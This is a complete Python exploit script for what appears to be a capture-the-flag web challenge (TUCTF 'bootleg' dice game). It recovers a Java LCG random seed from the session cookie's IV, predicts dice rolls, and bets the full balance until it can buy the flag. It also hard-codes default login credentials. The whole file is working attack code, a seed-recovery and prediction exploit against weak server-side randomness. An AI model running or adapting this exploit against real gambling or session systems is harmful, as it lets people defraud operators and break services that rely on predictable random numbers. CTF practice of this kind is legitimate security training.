import base64
import os
import re
import sys
import time

import requests

A = 0x5DEECE66D
B = 0xB
MASK = (1 << 48) - 1
A_INV = pow(A, -1, 1 << 48)


def s32(x):
    x &= 0xFFFFFFFF
    return x - (1 << 32) if x >= (1 << 31) else x


def s64(x):
    x &= 0xFFFFFFFFFFFFFFFF
    return x - (1 << 64) if x >= (1 << 63) else x


class JavaRandom:
    def __init__(self, seed):
        self.seed = (seed ^ A) & MASK

    def next(self, bits):
        self.seed = (self.seed * A + B) & MASK
        return self.seed >> (48 - bits)

    def next_int(self, bound=None):
        if bound is None:
            return s32(self.next(32))
        if bound & -bound == bound:
            return (bound * self.next(31)) >> 31
        while True:
            bits = self.next(31)
            val = bits % bound
            if bits - val + (bound - 1) < (1 << 31):
                return val


def recover_rand(iv):
    cs = []
    for i in range(4):
        b = iv[i * 4:i * 4 + 4]
        cs.append(b[0] | b[1] << 8 | b[2] << 16 | b[3] << 24)
    found = None
    for low in range(1 << 16):
        st = (cs[0] << 16) | low
        ss = st
        ok = True
        for c in cs[1:]:
            ss = (ss * A + B) & MASK
            if (ss >> 16) != c:
                ok = False
                break
        if ok:
            found = st
            break
    if found is None:
        return None
    s2 = ((found - B) * A_INV) & MASK
    s1 = ((s2 - B) * A_INV) & MASK
    return s64((s32(s1 >> 16) << 32) + s32(s2 >> 16))


def predict(rand, match, game):
    jr = JavaRandom(s64(rand + match + game))
    d1 = jr.next_int(6) + 1
    d2 = jr.next_int(6) + 1
    return d1, d2, d1 + d2


def multiplier(total):
    return 29 // (6 - abs(total - 7))


def base_url():
    base = os.environ.get("TARGET_URL") or os.environ.get("CTF_TARGET_URL")
    if not base:
        host = os.environ.get("CTF_HOST")
        port = os.environ.get("CTF_PORT")
        if host:
            scheme = "https" if port in (None, "", "443") else "http"
            base = scheme + "://" + host + (":" + port if port else "")
    if not base:
        base = "https://bootleg.tuctf.com"
    return base.rstrip("/")


def home(session, base):
    r = session.get(base + "/", timeout=20, allow_redirects=False)
    if r.status_code != 200:
        return None
    html = r.text
    bal = re.search(r"Account Balance: <b>(-?\d+)</b>", html)
    if not bal:
        return None
    gm = re.search(r"Current Game</span><strong>\x23(\d+)</strong>", html)
    sm = re.search(r'data-seconds="(\d+)"', html)
    return int(bal.group(1)), int(gm.group(1)) if gm else 0, int(sm.group(1)) if sm else 0


def login(session, base):
    user = os.environ.get("BOOTLEG_USER", "admintest")
    password = os.environ.get("BOOTLEG_PASS", "123456789")
    session.post(base + "/login", data={"username": user, "password": password}, timeout=20, allow_redirects=False)
    return bool(session.cookies.get("bl_session"))


def derive_match(session, base, rand, game):
    candidates = list(range(0, 200000))
    for _ in range(10):
        r = session.post(base + "/dice/roll", json={"guess": 7, "amount": 1}, timeout=20)
        if r.status_code != 200:
            return None
        data = r.json()
        d1 = data["d1"]
        d2 = data["d2"]
        h = home(session, base)
        if h is None:
            return None
        game2 = h[1]
        if game2 != game:
            game = game2
            candidates = [0]
            continue
        candidates = [m + 1 for m in candidates if predict(rand, m, game)[:2] == (d1, d2)]
        if len(candidates) == 1:
            return candidates[0], game
    return None


def win_to_million(session, base, rand, match, game):
    for _ in range(14):
        h = home(session, base)
        if h is None:
            return None
        bal, game2, secs = h
        if game2 != game:
            return None
        if bal >= 1000000:
            return bal
        if bal <= 0:
            return None
        d1, d2, total = predict(rand, match, game)
        r = session.post(base + "/dice/roll", json={"guess": total, "amount": bal}, timeout=20)
        if r.status_code != 200:
            return None
        data = r.json()
        if not data.get("won") or data.get("total") != total:
            return None
        match += 1
    h = home(session, base)
    return h[0] if h else None


def buy_flag(session, base):
    r = session.post(base + "/shop/buy", data={"item": "flag"}, timeout=20)
    flags = re.findall(r"TUCTF\{[^}]+\}", r.text)
    return flags[0] if flags else None


def main():
    base = base_url()
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0"})
    cookie = os.environ.get("BOOTLEG_COOKIE") or os.environ.get("BL_SESSION")
    if cookie:
        if cookie.startswith("bl_session="):
            cookie = cookie.split(";")[0].split("=", 1)[1]
        session.cookies.set("bl_session", cookie)
    for _ in range(4):
        h = home(session, base)
        if h is None:
            if not login(session, base):
                continue
            h = home(session, base)
            if h is None:
                continue
        bal, game, secs = h
        if secs < 25:
            time.sleep(secs + 2)
            h = home(session, base)
            if h is None:
                continue
            bal, game, secs = h
        token = session.cookies.get("bl_session")
        if not token or "." not in token:
            continue
        rand = recover_rand(base64.b64decode(token.split(".")[0]))
        if rand is None:
            continue
        derived = derive_match(session, base, rand, game)
        if derived is None:
            continue
        match, game = derived
        final = win_to_million(session, base, rand, match, game)
        if final is None:
            continue
        flag = buy_flag(session, base)
        if flag:
            print(flag)
            return 0
    return 1


if __name__ == "__main__":
    sys.exit(main())
